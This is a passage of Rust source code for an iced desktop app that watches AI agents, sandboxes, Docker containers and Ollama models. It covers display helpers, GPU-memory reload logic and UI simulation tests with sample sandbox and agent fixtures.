    wait: Duration,
    poll: Duration,
) -> anyhow::Result<()> {
    if let Err(err) = keeper(id, &Order::End) {
        let alive = is_alive();
        let gone = err.chain().any(|cause| {
            cause.downcast_ref::<std::io::Error>().is_some_and(|io| {
                io.kind() == std::io::ErrorKind::NotFound
                    || (!alive && io.kind() == std::io::ErrorKind::ConnectionRefused)
            })
        });
        if !gone {
            return Err(err.context("could not ask the agent to end"));
        }
    }
    let deadline = std::time::Instant::now() + wait;
    loop {
        if !is_alive() {
            return Ok(());
        }
        let now = std::time::Instant::now();
        if now >= deadline {
            anyhow::bail!("The agent did not stop within {} seconds.", wait.as_secs());
        }
        thread::sleep(poll.min(deadline.saturating_duration_since(now)));
    }
}

/// The window coming to the front or going behind another.
fn focus(event: iced::Event, _: event::Status, _: window::Id) -> Option<Message> {
    match event {
        iced::Event::Window(window::Event::Focused) => Some(Message::Focus(true)),
        iced::Event::Window(window::Event::Unfocused) => Some(Message::Focus(false)),
        _ => None,
    }
}

/// The words of `outcome` when they are about the view of the item `id`.
fn said<'a>(outcome: &'a Option<(String, String)>, id: &str) -> Option<&'a str> {
    outcome
        .as_ref()
        .filter(|(of, words)| of == id && !words.is_empty())
        .map(|(_, words)| words.as_str())
}

/// How long ago something was, `seconds` ago, in words: "12 min ago", "just now".
fn ago(seconds: u64) -> String {
    match look::span(seconds) {
        span if span.starts_with("under") => "just now".to_owned(),
        span => format!("{span} ago"),
    }
}

/// The separator of the folders of `path`: a backslash in a Windows path, else a slash.
fn separator(path: &str) -> char {
    if path.starts_with('/') { '/' } else { '\\' }
}

/// The path of `name` in the folder `folder` of a sandbox.
fn inside(folder: &str, name: &str) -> String {
    let separator = separator(folder);
    match folder.ends_with(separator) {
        true => format!("{folder}{name}"),
        false => format!("{folder}{separator}{name}"),
    }
}

/// The folder `folder` lies in; `None` at the top, `/` or `C:\`.
fn above(folder: &str) -> Option<String> {
    let separator = separator(folder);
    let (parent, _) = folder.trim_end_matches(separator).rsplit_once(separator)?;
    Some(match parent {
        "" => "/".to_owned(),
        drive if drive.ends_with(':') => format!("{drive}\\"),
        _ => parent.to_owned(),
    })
}

/// How large a file is, in words: "607 B", "4.2 KB", "1.3 GB".
fn size(bytes: u64) -> String {
    let kb = bytes as f64 / 1024.0;
    match bytes {
        0..1024 => format!("{bytes} B"),
        1024..1_048_576 => format!("{kb:.1} KB"),
        1_048_576..1_073_741_824 => format!("{:.1} MB", kb / 1024.0),
        _ => format!("{:.1} GB", kb / 1024.0 / 1024.0),
    }
}

/// Mini `26×22 px` pixel mascot portrait set into a recessed hardware well on a wall or History card.
fn card_portrait<'a>(kind: studio::sprites::SpriteKind, mode: Mode, clay: bool) -> Element<'a, Message> {
    let sprite = canvas(studio::scene::Portrait {
        kind,
        mode,
        clay,
        tick: 0,
        pose: studio::sprites::Pose::Waiting,
        carry: studio::sprites::Carry::None,
    })
    .width(22.0)
    .height(18.0);
    container(sprite)
        .padding([2.0, 2.0])
        .style(|_: &iced::Theme| container::Style {
            background: Some(look::DEEP.into()),
            border: iced::Border {
                color: look::WELL,
                width: 1.0,
                radius: 2.0.into(),
            },
            snap: true,
            ..Default::default()
        })
        .into()
}

/// Framed `50×44 px` mascot portrait at the top of an agent or local-model detail view.
fn view_portrait<'a>(kind: studio::sprites::SpriteKind, mode: Mode, clay: bool) -> Element<'a, Message> {
    let sprite = canvas(studio::scene::Portrait {
        kind,
        mode,
        clay,
        tick: 0,
        pose: studio::sprites::Pose::Waiting,
        carry: studio::sprites::Carry::None,
    })
    .width(44.0)
    .height(38.0);
    container(sprite)
        .padding([3.0, 3.0])
        .style(|_: &iced::Theme| container::Style {
            background: Some(look::DEEP.into()),
            border: iced::Border {
                color: ON_VIEW_SOFT.scale_alpha(0.35),
                width: 1.0,
                radius: look::ROUND_BUTTON.into(),
            },
            snap: true,
            ..Default::default()
        })
        .into()
}

/// Estimates how many visual wrapped lines `text` takes inside `max_cols` monospace columns
/// (matching `Wrapping::WordOrGlyph`: word breaks on spaces, glyph breaks on overlong tokens).
fn wrapped_row_count(text: &str, max_cols: usize) -> usize {
    let cols = max_cols.max(1);
    let mut rows = 0usize;
    for raw in text.split('\n') {
        let mut cur = 0usize;
        let mut row_started = false;
        for token in raw.split_inclusive(' ') {
            let w = token.chars().count();
            if row_started && cur + w > cols {
                rows += 1;
                cur = 0;
            }
            if w > cols {
                let full = w / cols;
                let rem = w % cols;
                rows += full;
                cur = rem;
                row_started = rem > 0;
            } else {
                cur += w;
                row_started = true;
            }
        }
        rows += 1;
    }
    rows.max(1)
}

/// Packs priority-ordered CRT telemetry paragraphs into a `max_lines` visual line budget so wrapped
/// `Wrapping::WordOrGlyph` text fills the tall CRT viewport cleanly without half-sliced bottom
/// glyphs or losing visible characters to early 43-char single-line truncation.
fn pack_crt_lines(items: &[(String, bool)], max_cols: usize, max_lines: usize) -> Vec<(String, bool)> {
    let cols = max_cols.max(8);
    let mut used = 0usize;
    let mut out = Vec::new();
    for (text, is_code) in items {
        if used >= max_lines {
            break;
        }
        let rem = max_lines - used;
        let needed = wrapped_row_count(text, cols);
        if needed <= rem {
            out.push((text.clone(), *is_code));
            used += needed;
        } else {
            let char_budget = (rem * cols).saturating_sub(2).max(8);
            let clipped = cut_word_boundary(text, char_budget);
            out.push((clipped, *is_code));
            break;
        }
    }
    out
}

/// Truncates `text` to at most `max` chars with trailing `…`, preferring a space boundary when one
/// sits in the last third of the budget so wrapped prose reads naturally.
fn cut_word_boundary(text: &str, max: usize) -> String {
    if text.chars().count() <= max {
        return text.to_owned();
    }
    let target = max.saturating_sub(1);
    let byte_end = text.char_indices().nth(target).map_or(text.len(), |(idx, _)| idx);
    let prefix = &text[..byte_end];
    let snap = prefix
        .rfind(' ')
        .filter(|&sp| sp >= byte_end * 2 / 3)
        .unwrap_or(byte_end);
    format!("{}…", prefix[..snap].trim_end())
}

/// The first line of a card: the dash of what the thing is doing, an optional mascot badge
/// matching Heron Studio, its name, and the control that folds the card (`fold`: its key, and
/// whether it is folded). `lit` is how far the dash shows: it blinks while in use.
fn card_name<'a>(
    name_of: &str,
    of: Square,
    column_width: f32,
    lit: f32,
    fold: Option<(String, bool)>,
    sprite: Option<(studio::sprites::SpriteKind, Mode, bool)>,
) -> Element<'a, Message> {
    let control = fold.map(|(key, folded)| fold_control(key, folded, of));
    let badge_room = if sprite.is_some() { 26.0 + look::S8 } else { 0.0 };
    let room = column_width - 2.0 * PAD - INDENT - badge_room - if control.is_some() { FOLD + look::S8 } else { 0.0 };
    let mut line = row![container(of.dash(lit)).width(INDENT).height(24).align_y(Center)].align_y(Center);
    if let Some((kind, mode, clay)) = sprite {
        line = line.push(card_portrait(kind, mode, clay)).push(space().width(look::S8));
    }
    line.push(
        container(name(cut(name_of, look::fits(room, look::BODY)), Tone::Card(of)))
            .width(Fill)
            .clip(true),
    )
    .push(control)
    .spacing(0)
    .into()
}

/// The control at the right of a card's name that folds the card or opens it again. It is a
/// button inside the card's own button, and keeps its clicks to itself.
fn fold_control<'a>(key: String, folded: bool, of: Square) -> Element<'a, Message> {
    let mark = canvas(graph::Chevron { folded, of }).width(look::S12).height(look::S12);
    let control = button(mark)
        .padding(look::S4)
        .style(look::fold(of))
        .on_press(Message::Fold(key.clone()));
    container(control).id(fold_id(&key)).into()
}

/// What the fold control of the card `key` is known by, to find it in tests.
fn fold_id(key: &str) -> iced::widget::Id {
    iced::widget::Id::from(format!("fold {key}"))
}

/// Inline row of raised clay metric plates without extra vertical margin (for the monitor card's
/// bottom telemetry strip).
fn plates_inline<'a>(numbers: Vec<String>, of: Square) -> Element<'a, Message> {
    let plates = numbers.into_iter().map(|number| {
        let face = container(fact(number, Tone::Card(of)))
            .padding(look::PLATE_PAD)
            .style(look::plate(of));
        container(face)
            .padding(Padding::ZERO.top(1))
            .style(look::plate_rim(of))
            .into()
    });
    Row::with_children(plates).spacing(look::S8).align_y(Center).into()
}

/// A card: on the wall, or of a session in History. Its face is a button that sends `opens`,
/// the view it opens; its rim stands one pixel above the face. Active and asking cards show
/// crisp CCTV corner reticle ticks echoing Heron Studio.
fn card<'a>(lines: Column<'a, Message>, of: Square, opens: Message) -> Element<'a, Message> {
    let body = container(lines.spacing(look::S8)).padding(PAD).width(Fill);
    let content: Element<'a, Message> = match of {
        Square::AtWork | Square::Asks => {
            stack![body, canvas(graph::CctvCorners { of }).width(Fill).height(Fill)].into()
        }
        _ => body.into(),
    };
    let face = button(content)
        .padding(0)
        .width(Fill)
        .style(look::card(of))
        .on_press(opens);
    container(face)
        .padding(Padding::ZERO.top(1))
        .style(look::card_rim(of))
        .into()
}

/// A button. What goes around it is one pixel taller than its face: on one that stands off
/// its ground, that pixel is the light along its top.
pub fn press<'a>(
    words: impl iced::widget::text::IntoFragment<'a>,
    kind: Press,
    message: Message,
) -> Element<'a, Message> {
    pressed(look::label(words), kind, message)
}

/// A button with `label` on it, as `press` makes one.
pub fn pressed<'a>(label: iced::widget::Text<'a>, kind: Press, message: Message) -> Element<'a, Message> {
    let face = button(label)
        // 6 above and below a 20 pixel line: 32 tall, a step of the scale.
        .padding([6.0, BUTTON_PAD])
        .style(look::press(kind))
        .on_press(message);
    container(face)
        .padding(Padding::ZERO.top(1))
        .style(look::press_rim(kind))
        .into()
}

/// Words in a view that lead somewhere when clicked.
fn link<'a>(words: impl iced::widget::text::IntoFragment<'a>, message: Message) -> Element<'a, Message> {
    button(look::linked(words))
        .padding(0)
        .style(look::link)
        .on_press(message)
        .into()
}

/// What names one question of one agent for as long as it is open. One OMP did not name goes
/// by when it was asked and by what it asks: the questions of one message share their time.
fn ask_key(item: &Item, ask: &Ask) -> String {
    match &ask.id {
        Some(id) => format!("{} {id}", item.id),
        None => {
            let mut asks = DefaultHasher::new();
            ask.prompt.hash(&mut asks);
            format!("{} {} {:x}", item.id, ask.at, asks.finish())
        }
    }
}

/// A question in a few words, the same on the wall and in a notification: the headline of its
/// form, as read once into `forms` when it was first seen, else the first line of its title.
pub(crate) fn headline(forms: &HashMap<String, (Form, Option<Answers>)>, item: &Item, ask: &Ask) -> String {
    match &ask.prompt {
        Prompt::Form { .. } => forms
            .get(&ask_key(item, ask))
            .map(|(form, _)| form.headline())
            .unwrap_or_default(),
        Prompt::Pick { title, .. }
        | Prompt::Confirm { title, .. }
        | Prompt::Write { title, .. }
        | Prompt::Rule { title, .. } => title.lines().next().unwrap_or_default().to_owned(),
    }
}

/// What the field to tell the agent `id` something is known by, so that its caret can be moved.
fn saying_id(id: &str) -> iced::widget::Id {
    iced::widget::Id::from(format!("saying {id}"))
}

/// Where something in the action log was done, in words: a sandbox by its name; a Docker
/// container, which only the window acts on, as one.
fn place(env_id: &str) -> String {
    match sight::docker_name(env_id) {
        Some(container) => format!("the Docker container {container}"),
        None => env_id.to_owned(),
    }
}

/// The reply to a question left unanswered, in OMP's words, which each harness's keeper puts in
/// its own.
fn unanswered() -> Map<String, Value> {
    Map::from_iter([("cancelled".to_owned(), Value::Bool(true))])
}

/// The answers to a form, as OMP takes them: under `data`.
fn form_reply(data: Map<String, Value>) -> Map<String, Value> {
    Map::from_iter([("data".to_owned(), Value::Object(data))])
}

/// `~` at the start of a path is the home folder, as in a shell.
fn with_home(path: &str) -> String {
    let home = std::env::var("HOME").unwrap_or_default();
    match path.strip_prefix('~') {
        Some(rest) if rest.is_empty() || rest.starts_with('/') => format!("{home}{rest}"),
        _ => path.to_owned(),
    }
}

/// Brings a Tern pane forward in its window.
fn show_in_tern(pane: u64) -> Result<String, String> {
    let out = Command::new("tern")
        .args(["focus", &pane.to_string()])
        .output()
        .map_err(|error| format!("Could not run tern: {error}"))?;
    match out.status.success() {
        true => Ok(String::new()),
        false => Err(format!(
            "Tern could not show it: {}",
            String::from_utf8_lossy(&out.stderr).trim()
        )),
    }
}

/// Runs `work` on a thread of its own, so that the window does not wait for it.
fn background<T: Send + 'static>(work: impl FnOnce() -> T + Send + 'static) -> impl Future<Output = T> {
    let (sender, receiver) = oneshot::channel();
    thread::spawn(move || {
        let _ = sender.send(work());
    });
    async move {
        receiver
            .await
            .expect("work done in the background ended without a word")
    }
}

/// Has Ollama let go of `model` and load it again as it was, and says how that went: where
/// the model lies after it is what Ollama says, not what was hoped for.
fn reload(
    unloader: fn(&str) -> anyhow::Result<()>,
    loader: fn(&str, u64, Option<u64>) -> anyhow::Result<u32>,
    model: &str,
    context: u64,
    keep_secs: Option<u64>,
) -> Result<String, String> {
    unloader(model).map_err(|error| format!("{model} could not be unloaded: {error:#}"))?;
    match loader(model, context, keep_secs) {
        Ok(0) => Ok(format!("{model} is loaded again, all of it on a graphics card.")),
        Ok(percent) => Err(format!(
            "{model} is loaded again, but {percent}% of it is in the PC's memory still: the cards filled up meanwhile."
        )),
        Err(error) => Err(format!(
            "{model} is unloaded, but could not be loaded again: {error:#}. The next request to it loads it."
        )),
    }
}

/// What would move a model that spilled into the PC's memory onto a graphics card.
enum Cure {
    /// Loading it again: it would fit on these now, "card 1" or "cards 0 and 1 together".
    Reload(String),
    /// Nothing right now: the cards are too full. Why, a line each.
    Full(Vec<String>),
    /// Nothing from here: it was started with part of it kept off the card.
    Started,
    /// Not known: no card tells its memory, or the runtime not how much the model takes.
    Unknown,
}

/// What would move `model`, which `runtime` holds, onto a graphics card, as the cards in
/// `meters` are free now. What the model takes in all, as its runtime counts it, must fit
/// beside what llama.cpp leaves free on each card (`model::room`). `others`: what other
/// programs hold on the cards.
fn cure(runtime: &str, model: &Loaded, meters: &[Meter], others: &[Other]) -> Cure {
    // Ollama puts as much of a model on the cards as fits there when it loads it. llama.cpp
    // and llama-swap are told how much on their command line, and do the same every time.
    if runtime != "ollama" {
        return Cure::Started;
    }
    let cards: Vec<(u32, u64)> = meters
        .iter()
        .filter_map(|meter| match meter.gauge {
            Gauge::Card(index) => Some((index, meter.free_mib)),
            Gauge::Ram => None,
        })
        .collect();
    if cards.is_empty() || model.memory_mib == 0 {
        return Cure::Unknown;
    }
    // What the model itself holds on a card comes free as it is unloaded.
    let own = |card: u32| -> u64 {
        let on_it = model.cards.iter().filter(|on| on.card == card);
        on_it.map(|on| on.mib).sum()
    };
    let freed: Vec<(u32, u64)> = cards.iter().map(|&(card, free)| (card, free + own(card))).collect();
    if let Some(room) = model::room(model.memory_mib, &freed) {
        let mut on: Vec<u32> = room.into_iter().map(|(card, _)| card).collect();
        on.sort_unstable();
        let on: Vec<String> = on.iter().map(u32::to_string).collect();
        return match on.split_last() {
            Some((last, [])) => Cure::Reload(format!("card {last}")),
            Some((last, first)) => Cure::Reload(format!("cards {} and {last} together", first.join(", "))),
            None => Cure::Unknown,
        };
    }
    let mut why = vec![format!(
        "It would not fit on a graphics card now: it needs about {}, beside the {} llama.cpp leaves free on each.",
        look::memory(model.memory_mib),
        look::memory(model::CARD_MARGIN)
    )];
    for (card, free) in cards {
        // The two that hold the most of it say enough.
        let held: Vec<String> = others
            .iter()
            .filter(|other| other.card == card)
            .take(2)
            .map(|other| format!("{} holds {}", other.name, look::memory(other.mib)))
            .collect();
        why.push(match held.is_empty() {
            true => format!("Card {card} has {} free.", look::memory(free)),
            false => format!("Card {card} has {} free: {}.", look::memory(free), held.join(" and ")),
        });
    }
    Cure::Full(why)
}

/// A whole number of 1 or more, typed into the limit called `what`.
fn whole(text: &str, what: &str) -> Result<u32, String> {
    match text.parse() {
        Ok(count) if count >= 1 => Ok(count),
        _ => Err(format!("{what} must be a whole number of 1 or more.")),
    }
}

/// GB typed into the limit called `what`, in MiB. It is 0.01 GB or more: less is shown as 0 GB
/// (`change::gb` keeps two decimals), and a question would offer to set the memory to that.
fn mib(text: &str, what: &str) -> Result<u64, String> {
    match text.parse::<f64>() {
        Ok(gb) if gb >= 0.01 && gb.is_finite() => Ok((gb * GB as f64).round() as u64),
        _ => Err(format!("{what} must be a number of GB of 0.01 or more, like 2 or 1.5.")),
    }
}

/// What kind of thing it is, in a word or two.
fn what(item: &Item) -> &'static str {
    match (&item.detail, item.isolation) {
        (Detail::Agent { .. }, _) => "agent",
        (Detail::Model { .. }, _) => "model runtime",
        (Detail::Incus { template: Some(_), .. }, _) => "sandbox",
        (Detail::Incus { .. }, Isolation::Vm) => "Incus machine",
        (Detail::Incus { .. }, _) => "Incus container",
        (Detail::Docker { .. }, _) => "Docker container",
    }
}

fn who(item: &Item) -> String {
    match item.kind {
        Kind::Agent => item.started_by.clone(),
        _ => format!("by {}", item.started_by),
    }
}

/// What it uses. `brief`: for the wall, where a column is narrow; else in whole words.
fn numbers(item: &Item, brief: bool) -> Vec<String> {
    let uses = item.uses;
    let mut numbers = Vec::new();
    numbers.extend(uses.cpu_percent.map(|percent| match brief {
        true => format!("{percent}%"),
        false => format!("{percent}% of a processor core"),
    }));
    numbers.extend(uses.memory_mib.map(|mib| match brief {
        true => look::memory(mib),
        false => format!("{} of memory", look::memory(mib)),
    }));
    numbers.extend(uses.gpu_mib.map(|mib| match brief {
        true => format!("{} GPU", look::memory(mib)),
        false => format!("{} on a graphics card", look::memory(mib)),
    }));
    match uses.network {
        Some(NetworkUse::None) => numbers.push("no network".to_owned()),
        Some(NetworkUse::Sites(1)) => numbers.push("1 site".to_owned()),
        Some(NetworkUse::Sites(count)) => numbers.push(format!("{count} sites")),
        Some(NetworkUse::Full) | None => {}
    }
    numbers
}

/// How a call ended, in words, and the tone for them: what is still running or went wrong
/// is said in the view's full ink, what went well steps back.
fn ending(action: &Action, now: SystemTime) -> (String, Color) {
    match action.verdict(now) {
        Verdict::Running(age) => (format!("{}:{:02}", age.as_secs() / 60, age.as_secs() % 60), ON_VIEW),
        Verdict::ExitCode("0") | Verdict::Done => ("done".to_owned(), ON_VIEW_SOFT),
        Verdict::ExitCode(code) => (format!("exit code {code}"), ON_VIEW),
        Verdict::TimedOut => ("timed out".to_owned(), ON_VIEW),
        Verdict::Failed(_) => ("refused".to_owned(), ON_VIEW),
        Verdict::Lost => ("no answer".to_owned(), ON_VIEW_SOFT),
    }
}

/// A stream that fires every `millis`, on a thread of its own that ends when the stream is dropped.
fn every(millis: &u64) -> mpsc::UnboundedReceiver<()> {
    let (sender, receiver) = mpsc::unbounded();
    let period = Duration::from_millis(*millis);
    thread::spawn(move || {
        loop {
            thread::sleep(period);
            if sender.unbounded_send(()).is_err() {
                break;
            }
        }
    });
    receiver
}

#[cfg(test)]
mod tests {
    use iced_test::{
        core::{
            Event, Font, Pixels, clipboard, mouse,
            renderer::Headless,
            widget::{Operation, operation},
        },
        futures::futures::{StreamExt, executor::block_on},
        runtime::{Action, UserInterface, user_interface::Cache},
        selector::{self, Selector},
    };
    use serde_json::json;

    use super::*;
    use crate::model::{Limits, Source, Trace, Uses, Worker};

    /// One simulated window at a time: two at once on the graphics card end the test program.
    pub(super) static ONE_AT_A_TIME: std::sync::Mutex<()> = std::sync::Mutex::new(());

    /// The messages a click on the words `on` sends (at `iced_test`'s 1024 px default width,
    /// tall enough for every lower button inside a centered CRT monitor modal to stay in view).
    pub(super) fn clicks(app: &App, on: &str) -> Vec<Message> {
        let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        let mut window =
            iced_test::Simulator::with_size(iced::Settings::default(), Size::new(1024.0, 960.0), app.view());
        window
            .click(on)
            .unwrap_or_else(|error| panic!("nothing to click that says {on:?}: {error:?}"));
        window.into_messages().collect()
    }

    /// Whether the window shows the words `text` somewhere.
    pub(super) fn shows(app: &App, text: &str) -> bool {
        let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        iced_test::simulator(app.view()).find(text).is_ok()
    }

    /// Whether the window, `size` large, shows the words `text` somewhere.
    pub(super) fn shows_in(app: &App, size: Size, text: &str) -> bool {
        let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        iced_test::Simulator::with_size(iced::Settings::default(), size, app.view())
            .find(text)
            .is_ok()
    }

    /// How the window draws the words that hold `needle`: laid out as Iced lays out plain text,
    /// read back glyph by glyph left to right, without the marks that draw nothing.
    pub(super) fn drawn(app: &App, needle: &str) -> String {
        let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        let words = iced_test::simulator(app.view())
            .find(|candidate: selector::Candidate<'_>| match candidate {
                selector::Candidate::Text { content, .. } if content.contains(needle) => Some(content.to_owned()),
                _ => None,
            })
            .unwrap_or_else(|error| panic!("the window shows nothing that holds {needle:?}: {error:?}"));
        look::tests::laid_out(&words).replace('\u{200e}', "")
    }

    /// Draws the window into a picture, as the screen shows it: what is only drawn, such as the
    /// hint in an empty field, is laid out then.
    fn painted(app: &App) {
        let _turn = ONE_AT_A_TIME.lock().unwrap_or_else(std::sync::PoisonError::into_inner);
        iced_test::simulator(app.view())
            .snapshot(&look::theme(Mode::LightGrey))
            .expect("a picture of the window");
    }

    /// The window, drawn by hand. `redraw` draws it anew after a change with its widgets keeping
    /// what they hold (focus, how far they are scrolled), as the real window does; a simulator
    /// starts from nothing each time.
    pub(super) type Ui<'a> = UserInterface<'a, Message, iced::Theme, iced::Renderer>;

    /// A renderer like the simulator's.
    pub(super) fn renderer() -> iced::Renderer {
        let backend = std::env::var("ICED_TEST_BACKEND").ok();
        block_on(<iced::Renderer as Headless>::new(
            Font::with_name("Fira Sans"),
            Pixels(16.0),
            backend.as_deref(),
        ))
        .expect("a renderer")
    }

    /// Draws `app` anew, at the simulator's size, with what its widgets held in `kept`, and lets
    /// `act` work on it. Gives back what the widgets hold then, and the messages sent.
    pub(super) fn redraw(
        app: &App,
        kept: Cache,
        renderer: &mut iced::Renderer,
        act: impl FnOnce(&mut Ui<'_>, &mut iced::Renderer, &mut Vec<Message>),
    ) -> (Cache, Vec<Message>) {
        let mut ui = UserInterface::build(app.view(), Size::new(1024.0, 768.0), kept, renderer);
        let mut messages = Vec::new();
        act(&mut ui, renderer, &mut messages);
        (ui.into_cache(), messages)
    }

    /// Everything `selector` finds in `ui`, in the order of the widget tree.
    pub(super) fn found<S>(ui: &mut Ui<'_>, renderer: &iced::Renderer, selector: S) -> Vec<S::Output>
    where
        S: Selector + Send,
        S::Output: Clone + Send,
    {
        let mut finding = selector.find_all();
        ui.operate(renderer, &mut operation::black_box(&mut finding));
        match finding.finish() {
            operation::Outcome::Some(all) => all,
            _ => Vec::new(),
        }
    }

    /// Hands `events` to `ui`, with the pointer at `cursor`.
    pub(super) fn simulate(
        ui: &mut Ui<'_>,
        renderer: &mut iced::Renderer,
        messages: &mut Vec<Message>,
        cursor: mouse::Cursor,
        events: impl IntoIterator<Item = Event>,
    ) {
        let events: Vec<Event> = events.into_iter().collect();
        let _ = ui.update(&events, cursor, renderer, &mut clipboard::Null, messages);
    }

    /// The messages `task` ends in, once the work it set going is done.
    pub(super) fn outputs(task: Task<Message>) -> Vec<Message> {
        let Some(stream) = iced_test::runtime::task::into_stream(task) else {
            return Vec::new();
        };
        let outputs = stream.filter_map(|action| async move {
            match action {
                Action::Output(message) => Some(message),
                _ => None,
            }
        });
        block_on(outputs.collect())
    }

    fn sandbox(name: &str) -> Item {
        Item {
            id: format!("incus:ai-sandbox/{name}"),
            source: Source::Incus,
            kind: Kind::Machine,
            isolation: Isolation::Container,
            name: name.to_owned(),
            running: true,
            started_by: "MCP: Test the sandbox tools".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: "running".to_owned(),
            active: false,
            since: None,
            detail: Detail::Incus {
                project: "ai-sandbox".to_owned(),
                template: Some("debian-13".to_owned()),
                task: Some("build the parser".to_owned()),
                expires_at: None,
                snapshots: Vec::new(),
                limits: Limits {
                    cpus: Some(2),
                    memory_mib: Some(2048),
                    disk_gib: Some(10),
                },
                asks: Vec::new(),
            },
            ending: Some(Ending::Sandbox { name: name.to_owned() }),
        }
    }

    /// Docker's full id for the container `docker` makes.
    const CONTAINER_ID: &str = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";

    /// A Docker container, of the compose project `compose` when there is one.
    fn docker(name: &str, compose: Option<&str>) -> Item {
        Item {
            id: format!("docker:{name}"),
            source: Source::Docker,
            kind: Kind::Machine,
            isolation: Isolation::Container,
            name: name.to_owned(),
            running: true,
            started_by: "you, by hand".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: "running".to_owned(),
            active: false,
            since: None,
            detail: Detail::Docker {
                container_id: CONTAINER_ID.to_owned(),
                image: "busybox".to_owned(),
                ports: String::new(),
            },
            ending: Some(Ending::Container {
                id: CONTAINER_ID.to_owned(),
                name: name.to_owned(),
                compose: compose.map(str::to_owned),
            }),
        }
    }

    /// The view of a container `docker` makes has read what it may use: 512 MB of memory and
    /// no other limit. `removes_itself`: it was made with --rm and runs.
    fn read_limits(app: &mut App, removes_itself: bool) {
        app.seen.insert(
            Want::DockerLimits {
                id: CONTAINER_ID.to_owned(),
            },
            Seen::Limits(change::DockerLimits {
                cpus: None,
                memory_mib: Some(512),
                restart: "no".to_owned(),
                removes_itself,
            }),
        );
    }

    /// A window with `item` on its wall and its view open.
    fn viewing(item: Item) -> App {
        let mut app = App::new(Some(Open::Thing(item.id.clone())), Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![item],
            ..Sight::default()
        })));
        app
    }

    /// Clicks "No" and checks that it sends only `KeepIt`, which sets nothing going.
    fn says_no(app: &mut App) {
        let no = clicks(app, "No");
        assert!(matches!(&no[..], [Message::KeepIt]), "No sent {} messages", no.len());
        for message in no {
            assert_eq!(app.update(message).units(), 0, "No set something going");
        }
    }

    /// An agent Heron started that asks which colour, as its keeper reports it.
    fn asking_worker() -> Item {
        Item {
            id: "worker:ab12".to_owned(),
            source: Source::Process,
            kind: Kind::Agent,
            isolation: Isolation::Process,
            name: "Pick a colour".to_owned(),
            running: true,
            started_by: "Heron".to_owned(),
            owner: None,
            uses: Uses::default(),
            now: "asks you something".to_owned(),
            active: false,
            since: Some(1_795_306_134),
            detail: Detail::Agent {
                state_file: None,
                harness: "omp".to_owned(),
                pid: 4242,
                folder: Some("/home/u/work".to_owned()),
                pane: None,
                session_file: None,
                last_deed: None,
                helpers: Vec::new(),
                asks: vec![Ask {
                    id: Some("f1".to_owned()),
                    at: 1_795_306_134,
                    prompt: Prompt::Form {
                        html: r#"<form><fieldset><legend>Which colour?</legend>
                            <label><input type="radio" name="colour" value="red"> Red</label>
                            <label><input type="radio" name="colour" value="blue"> Blue</label>
                            </fieldset></form>"#
                            .to_owned(),
                    },
                }],
                worker: Some(Worker {
                    id: "ab12".to_owned(),
                    task: "Pick a colour".to_owned(),
                    model: None,
                    said: None,
                    ended: None,
                }),
            },
            ending: Some(Ending::Worker { id: "ab12".to_owned() }),
        }
    }

    pub(super) fn feed(app: &mut App, messages: Vec<Message>) {
        for message in messages {
            let _ = app.update(message);
        }
    }

    #[test]
    fn a_click_opens_a_view_from_the_wall_or_from_the_log_and_close_closes_it() {
        let mut app = App::new(None, Mode::LightGrey);
        let _ = app.update(Message::Watch(Update::Sight(Sight {
            items: vec![sandbox("debian-13-abc123")],
            ..Sight::default()
        })));
        let _ = app.update(Message::Tab(wall::Tab::Containers));
        // A sandbox that is gone is not on the wall, only in the log of what was done.
        let gone = json!({"time": "2026-11-20T21:00:00.000Z", "event": "call", "call_id": "a", "session": "s", "client": "omp 1",
            "tool": "exec", "arguments": {"env_id": "debian-13-gone00", "command": "uname -r"}});
        let _ = app.update(Message::Watch(Update::Log(vec![serde_json::from_value(gone).unwrap()])));

        let from_wall = clicks(&app, "debian-13-abc123");
        assert!(
            matches!(&from_wall[..], [Message::Open(Open::Thing(key))] if key == "incus:ai-sandbox/debian-13-abc123")
        );
        feed(&mut app, from_wall);
        // Its view names who started it and what it is for.
        clicks(&app, "Started by");
        clicks(&app, "MCP: Test the sandbox tools");
        clicks(&app, "build the parser");
        let closed = clicks(&app, "Close");
        assert!(matches!(&closed[..], [Message::Close]));
        feed(&mut app, closed);

        let history = clicks(&app, "History");
        assert!(matches!(&history[..], [Message::Open(Open::History)]));
        feed(&mut app, history);
        // What agents did in sandboxes is a tab of History.
        let log = clicks(&app, "In sandboxes");
        assert!(matches!(
            &log[..],
            [Message::Past(history_view::Act::Tab(history_view::Tab::Sandboxes))]
        ));
        feed(&mut app, log);
        let from_log = clicks(&app, "$ uname -r");
        assert!(matches!(&from_log[..], [Message::Open(Open::Thing(key))] if key == "debian-13-gone00"));
        feed(&mut app, from_log);
        clicks(&app, "It no longer exists.");
    }

    #[test]
    fn a_view_keeps_what_its_sources_say_only_while_it_is_open() {
        let mut app = App::new(Some(Open::Thing("debian-13-abc123".to_owned())), Mode::LightGrey);
        let _ = app.update(Message::View((Want::Cards, Seen::Lines(vec!["a line".to_owned()]))));
        assert_eq!(app.seen.len(), 1);
        // Opening what is open already is not a change.
        let _ = app.update(Message::Open(Open::Thing("debian-13-abc123".to_owned())));
        assert_eq!(app.seen.len(), 1);
        let _ = app.update(Message::Open(Open::History));
        assert!(app.seen.is_empty());
        let _ = app.update(Message::View((Want::Cards, Seen::Lines(Vec::new()))));
        let _ = app.update(Message::Close);
        assert!(app.seen.is_empty() && app.open.is_none());
    }

    /// An agent's name is its terminal's title, which the agent can set to anything: a
    /// sandbox's name, or another agent's id. What is opened by id is that item, and what the
    /// action log opens by a sandbox's bare name is that sandbox.
    #[test]
    fn an_item_is_found_by_its_id_and_a_sandbox_by_its_name_before_an_agent_titled_so() {
        let agent = |pid: u32, name: &str| Item {
            id: format!("process:{pid}"),
            source: Source::Process,
            kind: Kind::Agent,
            isolation: Isolation::Process,
            name: name.to_owned(),
            detail: Detail::Agent {
                state_file: None,
                harness: "claude".to_owned(),
                pid,
                folder: None,
                pane: Some(u64::from(pid)),
                session_file: None,
                last_deed: None,
                helpers: Vec::new(),
